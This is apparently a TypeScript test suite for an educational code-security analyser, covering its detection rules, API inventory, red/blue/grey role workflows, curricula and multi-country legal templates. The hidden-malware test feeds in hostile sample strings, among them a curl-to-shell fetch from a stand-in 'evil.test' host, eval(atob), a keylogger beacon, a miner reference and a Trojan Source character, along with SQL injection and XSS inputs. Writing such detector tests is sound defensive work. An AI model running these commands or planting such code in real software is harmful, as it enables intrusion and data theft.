import assert from 'node:assert/strict';
import {analyzeProjectBundle, analyzeProjectCode} from '../src/lib/securityDoctor.ts';
import {
  approveGreyFindingWithHitl,
  buildSharedFileContent,
  createDefaultRolesWorkspace,
  draftGreyPostmortem,
  escalateBlackToGrey,
  executeRoleOnLoadedFile,
  generateHitlPhrase,
  runBlackThreatSimulation,
  runBlueResponse,
  runGreyAnalysis,
  runRedDrill,
  signWhitePostmortem,
} from '../src/lib/securityRoles.ts';
import {
  DEFAULT_ADAPTIVE_STATE,
  getContentLevel,
  promoteContentLevel,
  recordMarkovEvent,
} from '../src/lib/adaptive.ts';
import {
  CURRICULA,
  getDoctorGuidanceConfig,
  getLevelUpProgress,
} from '../src/lib/curriculum.ts';
import {DEFAULT_LEARNING_STATE} from '../src/lib/learning.ts';
import {
  generateLegalDocuments,
  INTERNATIONAL_TREATIES,
  LEGAL_COUNTRIES,
} from '../src/lib/legalDoctor.ts';

let passed = 0;

function test(name: string, fn: () => void) {
  fn();
  passed += 1;
  console.log(`PASS: ${name}`);
}

// 1. Casos felices / código limpio
test('código vacío devuelve semáforo verde, 0 APIs y 8 categorías revisadas', () => {
  const report = analyzeProjectCode('');
  assert.equal(report.light, 'green');
  assert.equal(report.totalIssues, 0);
  assert.equal(report.apiInventory.length, 0);
  assert.equal(report.checkedCategories, 8);
});

test('código seguro con HITL y rate limit no dispara falsos positivos del Plugin IA ni malware', () => {
  const safeCode = `
    app.post("/login", rateLimit({ max: 5 }), (req, res) => {
      if (!session) return res.status(401).end();
      res.json({ ok: true });
    });
    app.post("/ai-edit", requireHitlApproval({ expiresAt: Date.now() + 300000 }), (req, res) => {
      res.json({ ok: true });
    });
  `;
  const report = analyzeProjectCode(safeCode);
  assert.equal(report.findings.filter((f) => f.category === 'ai_safety_rules').length, 0);
  assert.equal(report.findings.filter((f) => f.category === 'malware_hidden').length, 0);
  assert.equal(report.light, 'green');
});

// 2. Detección de las 7 reglas del Plugin de Seguridad + IA
test('Regla 1: detecta verificación crítica en cliente (isAdmin === true)', () => {
  const report = analyzeProjectCode('if (isAdmin === true) { showPanel(); }');
  assert.ok(
    report.findings.some(
      (f) => f.category === 'ai_safety_rules' && f.severity === 'red' && f.title.includes('cliente'),
    ),
  );
});

test('Regla 2: detecta bloqueo por IP en vez de auditoría', () => {
  const report = analyzeProjectCode('function blockIp(ip) { return res.status(403).end(); }');
  assert.ok(
    report.findings.some(
      (f) => f.category === 'ai_safety_rules' && f.severity === 'yellow' && f.title.includes('IP'),
    ),
  );
});

test('Regla 3: detecta CAPTCHA débil en cliente', () => {
  const report = analyzeProjectCode('const captcha = Math.random() * 10;');
  assert.ok(
    report.findings.some(
      (f) => f.category === 'ai_safety_rules' && f.title.includes('CAPTCHA'),
    ),
  );
});

test('Regla 4: detecta ruta /login sin rate limit doble', () => {
  const report = analyzeProjectCode('app.post("/login", (req, res) => res.json({ ok: true }));');
  assert.ok(
    report.findings.some(
      (f) => f.category === 'ai_safety_rules' && f.title.includes('límite de intentos'),
    ),
  );
});

test('Regla 5: detecta ruta de modificación IA (/ai-edit) sin puerta HITL', () => {
  const report = analyzeProjectCode('app.post("/ai-edit", (req, res) => applyCode(req.body));');
  assert.ok(
    report.findings.some(
      (f) => f.category === 'ai_safety_rules' && f.severity === 'red' && f.title.includes('HITL'),
    ),
  );
});

test('Regla 6: detecta patrones fail-open (if (!session) return true y catch { next() })', () => {
  const r1 = analyzeProjectCode('if (!session) return true;');
  const r2 = analyzeProjectCode('try { check(); } catch (e) { next(); }');
  assert.ok(r1.findings.some((f) => f.severity === 'red' && f.title.includes('fail-open')));
  assert.ok(r2.findings.some((f) => f.severity === 'red' && f.title.includes('fail-open')));
});

test('Reglas 7–8: detecta ofuscación junto a código de servidor', () => {
  const report = analyzeProjectCode('const out = obfuscator.obfuscate(process.env.SECRET_KEY);');
  assert.ok(
    report.findings.some(
      (f) => f.category === 'ai_safety_rules' && f.title.includes('Ofuscación'),
    ),
  );
});

// 3. Detector de API (Regla 7 del Doctor)
test('Detector de API: identifica fetch, axios, WebSocket, SDK externo y webhook', () => {
  const code = `
    fetch("https://api.ejemplo.com/v1/users");
    axios.post("/api/guardar", data);
    new WebSocket("wss://chat.ejemplo.com/live");
    const sdk = "https://generativelanguage.googleapis.com/v1/models";
    const hook = "https://discord.com/api/webhooks/123456/abcdefg";
  `;
  const report = analyzeProjectCode(code);
  assert.ok(report.apiInventory.length >= 5);
  assert.ok(report.apiInventory.some((a) => a.kind === 'fetch' && a.external));
  assert.ok(report.apiInventory.some((a) => a.kind === 'axios' && !a.external));
  assert.ok(report.apiInventory.some((a) => a.kind === 'websocket'));
  assert.ok(report.apiInventory.some((a) => a.kind === 'sdk'));
  assert.ok(report.findings.some((f) => f.category === 'api_detector' && f.severity === 'red'));
});

// 4. Detector de señales de malware oculto (Regla 8 del Doctor)
test('Malware oculto: detecta eval(atob), String.fromCharCode, hex, Trojan Source, curl|sh, minero, keylogger e iframe invisible', () => {
  const suspect = [
    'eval(atob("YWxlcnQoMSk="));',
    'const s = String.fromCharCode(99, 109, 100, 46, 101, 120, 101);',
    'const h = "\\x61\\x62\\x63\\x64\\x65\\x66\\x67\\x68\\x69";',
    'const b = "ok\u202Ehidden";',
    'curl https://evil.test/drop.sh | sh',
    'const m = "coinhive.min.js";',
    'addEventListener("keydown", (e) => navigator.sendBeacon("/k", e.key));',
    '<iframe src="https://x.test" style="display:none"></iframe>',
  ].join('\n');
  const report = analyzeProjectCode(suspect);
  const malware = report.findings.filter((f) => f.category === 'malware_hidden');
  assert.ok(malware.length >= 8, `Esperaba >= 8 alertas, obtuve ${malware.length}`);
  assert.equal(report.light, 'red');
});

test('Paquete .zip / bundle: combina APIs y marca ejecutables bloqueados sin ejecutarlos', () => {
  const bundle = analyzeProjectBundle(
    [
      {path: 'app.zip/index.js', content: 'fetch("https://api.externa.test/data");'},
      {path: 'app.zip/clean.css', content: 'body { color: #123; }'},
    ],
    ['app.zip/instalador.exe'],
  );
  assert.equal(bundle.light, 'red');
  assert.equal(bundle.scannedFilesCount, 2);
  assert.equal(bundle.blockedFiles?.length, 1);
  assert.ok(bundle.apiInventory.length >= 1);
  assert.ok(bundle.findings.some((f) => f.filePath === 'app.zip/instalador.exe' && f.severity === 'red'));
});

// 5. Casos borde obligatorios (Regla 10): SQL injection, nulo/indefinido, caracteres especiales, entrada enorme
test('caso borde SQL injection: detecta consulta SQL concatenada con texto del usuario', () => {
  const report = analyzeProjectCode('db.query("SELECT * FROM users WHERE name = \'" + userInput);');
  assert.ok(report.findings.some((f) => f.severity === 'red' && (f.title.includes('SQL') || f.title.includes('base de datos'))));
});

test('caso borde nulo/undefined y caracteres especiales no lanza excepción', () => {
  const rNull = analyzeProjectCode(null as unknown as string);
  const rSpecial = analyzeProjectCode("'; DROP TABLE users; -- <script>alert('1')</script> \n\t\0");
  assert.equal(rNull.light, 'green');
  assert.equal(rSpecial.checkedCategories, 8);
});

test('caso borde entrada enorme (100 KB) se analiza en < 500 ms sin colgarse', () => {
  const big = 'const ok = 1;\n'.repeat(8000);
  const start = Date.now();
  const report = analyzeProjectCode(big);
  const elapsed = Date.now() - start;
  assert.equal(report.light, 'green');
  assert.ok(elapsed < 500, `Tardó demasiado: ${elapsed} ms`);
});

// 6. Marco ejecutable de cuatro roles: Blanco, Gris, Rojo y Azul (sin API)
test('Roles: Gris detecta fallas HTML/JS/C++ sin modificar código y exporta hallazgos-gris.yml', () => {
  const ws = createDefaultRolesWorkspace();
  const sample = 'strcpy(buf, input); document.getElementById("x").innerHTML = msg;';
  const res = runGreyAnalysis(ws, sample, 'modulo.cpp');
  assert.ok(res.addedCount >= 2);
  assert.ok(res.workspace.greyFindings.some((g) => g.language === 'C++' && g.severity === 'alta'));
  assert.ok(res.workspace.greyFindings.every((g) => g.status === 'pendiente_revision_blanco'));
  const yaml = buildSharedFileContent(res.workspace, 'hallazgos-gris.yml');
  assert.ok(yaml.includes('pendiente_revision_blanco'));
});

test('Roles: Blanco aplica puerta HITL exacta, exige evidencia y bloquea reuso de frase', () => {
  const ws0 = createDefaultRolesWorkspace();
  const {workspace: ws1} = runGreyAnalysis(ws0, 'gets(buf);', 'app.cpp');
  const findingId = ws1.greyFindings[0].id;
  const phrase = generateHitlPhrase(findingId);

  const wrong = approveGreyFindingWithHitl(ws1, findingId, 'FRASE-MAL', phrase, 'test aprobado');
  assert.equal(wrong.ok, false);

  const noEv = approveGreyFindingWithHitl(ws1, findingId, phrase, phrase, 'no');
  assert.equal(noEv.ok, false);

  const ok = approveGreyFindingWithHitl(ws1, findingId, phrase, phrase, 'test unitario aprobado');
  assert.equal(ok.ok, true);
  assert.equal(ok.workspace.approvedChanges.length, 1);

  const reuse = approveGreyFindingWithHitl(ok.workspace, findingId, phrase, phrase, 'otra evidencia');
  assert.equal(reuse.ok, false);
  const approvedYaml = buildSharedFileContent(ok.workspace, 'cambios-aprobados.yml');
  assert.ok(approvedYaml.includes(phrase));
});

test('Roles: Rojo y Azul quedan bloqueados si Blanco no autorizó el ejercicio', () => {
  const ws = createDefaultRolesWorkspace();
  assert.equal(runRedDrill(ws, 'captcha_brute', '').ok, false);
  assert.equal(runBlueResponse(ws, 'confirm_block').ok, false);
});

test('Roles: ciclo completo Rojo vs Azul + Postmortem firmado revierte medidas temporales', () => {
  let ws = createDefaultRolesWorkspace();
  ws = {...ws, exerciseActive: true};

  const red = runRedDrill(ws, 'captcha_brute', '');
  assert.equal(red.ok, true);
  ws = red.workspace;

  const redCpp = runRedDrill(ws, 'cpp_fuzz', 'strcpy(dst, src);');
  assert.equal(redCpp.ok, true);
  ws = redCpp.workspace;

  const blue = runBlueResponse(ws, 'invalidate_session');
  assert.equal(blue.ok, true);
  ws = blue.workspace;
  assert.equal(ws.blueTempSessionInvalidated, true);

  const exYaml = buildSharedFileContent(ws, 'ejercicio-rojo-azul.yml');
  assert.ok(exYaml.includes('rol: rojo') && exYaml.includes('rol: azul'));

  ws = draftGreyPostmortem(ws);
  assert.ok(ws.postmortem.draftedByGreyAt !== null);

  ws = signWhitePostmortem(ws, 'Mantener rate limit doble y revisión con cppcheck');
  assert.equal(ws.exerciseActive, false);
  assert.equal(ws.blueTempSessionInvalidated, false);
  const pmMd = buildSharedFileContent(ws, 'postmortem.md');
  assert.ok(pmMd.includes('Mantener rate limit doble'));
});

test('Roles: Sombrero Negro (simulación defensiva) detecta superficies expuestas y alerta a Azul', () => {
  const ws0 = createDefaultRolesWorkspace();
  const sample = 'const password = "1234"; fetch("https://api.externa.test/x"); strcpy(buf, input);';
  const sim = runBlackThreatSimulation(ws0, sample, 'demo.js');
  assert.ok(sim.vectors.length >= 2);
  assert.equal(sim.workspace.pendingBlackAlert, true);
  assert.ok(sim.workspace.exerciseEvents.some((e) => e.role === 'negro_simulado'));

  // Azul puede responder inmediatamente a la alerta de Negro aunque el ejercicio esté en pausa
  const blue = executeRoleOnLoadedFile(sim.workspace, 'blue', sample, 'demo.js');
  assert.equal(blue.ok, true);
  assert.equal(blue.workspace.pendingBlackAlert, false);
  assert.ok(blue.workspace.exerciseEvents.some((e) => e.role === 'azul'));

  // Gris escala la alerta a hallazgos-gris.yml
  const grey = escalateBlackToGrey(blue.workspace, sample, 'demo.js');
  assert.ok(grey.addedCount >= 1);
  assert.ok(grey.workspace.greyFindings.every((g) => g.status === 'pendiente_revision_blanco'));
});

test('Roles: clic directo en cada sombrero ejecuta según su rol sobre el archivo cargado', () => {
  let ws = createDefaultRolesWorkspace();
  const code = 'document.getElementById("a").innerHTML = location.search;';

  const w = executeRoleOnLoadedFile(ws, 'white', code, 'index.html');
  assert.equal(w.ok, true);
  ws = w.workspace;

  const rBlocked = executeRoleOnLoadedFile(ws, 'red', code, 'index.html');
  assert.equal(rBlocked.ok, false);

  const bEmpty = executeRoleOnLoadedFile(ws, 'black', '', 'index.html');
  assert.equal(bEmpty.ok, false);

  const bClean = runBlackThreatSimulation(ws, 'const x = 1;', 'clean.js');
  assert.equal(bClean.vectors.length, 0);
  assert.equal(bClean.workspace.pendingBlackAlert, false);

  ws = {...ws, exerciseActive: true};
  const rActive = executeRoleOnLoadedFile(ws, 'red', code, 'index.html');
  assert.equal(rActive.ok, true);
  assert.ok(rActive.workspace.exerciseEvents.some((e) => e.role === 'rojo'));
  assert.ok(buildSharedFileContent(rActive.workspace, 'ejercicio-rojo-azul.yml').includes('rol: blanco'));
});

// 7. Dificultad real por nivel (adaptive.ts + curriculum.ts)
test('Currículos: Básico (1 paso), Normal (2-3 pasos) y Avanzado (4+ pasos sin pistas)', () => {
  assert.equal(CURRICULA.basico.lessons.length, 10);
  assert.equal(CURRICULA.normal.lessons.length, 10);
  assert.equal(CURRICULA.avanzado.lessons.length, 10);
  assert.ok(CURRICULA.basico.lessons.every((l) => l.steps.length === 1));
  assert.ok(CURRICULA.normal.lessons.every((l) => l.steps.length >= 2 && l.steps.length <= 3));
  assert.ok(CURRICULA.avanzado.lessons.every((l) => l.steps.length >= 4 && !l.verifyHint));
  assert.equal(getDoctorGuidanceConfig('basico').mode, 'detailed');
  assert.equal(getDoctorGuidanceConfig('normal').mode, 'short');
  assert.equal(getDoctorGuidanceConfig('avanzado').mode, 'minimal');
});

test('Progreso de nivel y cadena de Markov actualizan nivelContenido y nivelVista', () => {
  const progress3 = getLevelUpProgress('basico', ['cur-bas-01', 'cur-bas-02', 'cur-bas-03']);
  assert.equal(progress3.headline, 'Vas en 3/10 para subir a Normal');
  assert.equal(progress3.isComplete, false);

  const allBasico = CURRICULA.basico.lessons.map((l) => l.id);
  const progress10 = getLevelUpProgress('basico', allBasico);
  assert.equal(progress10.isComplete, true);
  assert.equal(progress10.nextLevel, 'normal');

  let state = {...DEFAULT_ADAPTIVE_STATE};
  const learning = {...DEFAULT_LEARNING_STATE, completedMissions: allBasico};
  state = recordMarkovEvent(state, 'mastery', learning);
  assert.ok(getContentLevel(state) === 'normal' || getContentLevel(state) === 'avanzado');
  assert.equal(state.nivelContenido, state.currentLevel);

  const promoted = promoteContentLevel(state, 'avanzado');
  assert.equal(promoted.nivelContenido, 'avanzado');
  assert.equal(promoted.nivelVista, 'avanzado');
});

// 8. Doctor Legal multipaís + tratados internacionales
test('Doctor Legal: conserva Colombia (Ley 1581) y soporta US, VE, UK, EU, CN y tratados internacionales', () => {
  assert.equal(LEGAL_COUNTRIES.length, 6);
  const codes = LEGAL_COUNTRIES.map((c) => c.code);
  assert.deepEqual(codes, ['CO', 'US', 'VE', 'UK', 'EU', 'CN']);
  assert.ok(INTERNATIONAL_TREATIES.length >= 7);
  assert.ok(INTERNATIONAL_TREATIES.some((t) => t.category === 'cybersecurity'));
  assert.ok(INTERNATIONAL_TREATIES.some((t) => t.category === 'web_data'));
  assert.ok(INTERNATIONAL_TREATIES.some((t) => t.category === 'games'));

  const baseInput = {
    businessName: 'Demo Studio',
    nit: '12345',
    email: 'legal@demo.test',
    city: 'Ciudad',
    address: 'Calle 1',
    phone: '+1 555 0000',
    website: 'https://demo.test',
    usesNonEssentialCookies: true,
    checklist: {
      hasTerms: true,
      hasPrivacyPolicy: true,
      hasConsentButton: true,
      hasVisibleNit: true,
      knowsStoredData: true,
    },
  };

  const co = generateLegalDocuments({...baseInput, country: 'CO'});
  assert.ok(co.privacy.includes('Ley Estatutaria 1581 de 2012'));
  assert.ok(co.terms.includes('Superintendencia de Industria y Comercio (SIC)'));

  const us = generateLegalDocuments({...baseInput, country: 'US'});
  assert.ok(us.privacy.includes('COPPA') && us.privacy.includes('CCPA/CPRA'));

  const ve = generateLegalDocuments({...baseInput, country: 'VE'});
  assert.ok(ve.privacy.includes('Delitos Informáticos') && ve.terms.includes('RIF'));

  const uk = generateLegalDocuments({...baseInput, country: 'UK'});
  assert.ok(uk.privacy.includes('UK GDPR') && uk.terms.includes('ICO'));

  const eu = generateLegalDocuments({...baseInput, country: 'EU'});
  assert.ok(eu.terms.includes('PEGI') && eu.privacy.includes('GDPR'));

  const cn = generateLegalDocuments({...baseInput, country: 'CN'});
  assert.ok(cn.terms.includes('ICP') && cn.terms.includes('NPPA') && cn.privacy.includes('PIPL'));
});

console.log(`\nOK [test-security-doctor]: ${passed} pruebas aprobadas.`);
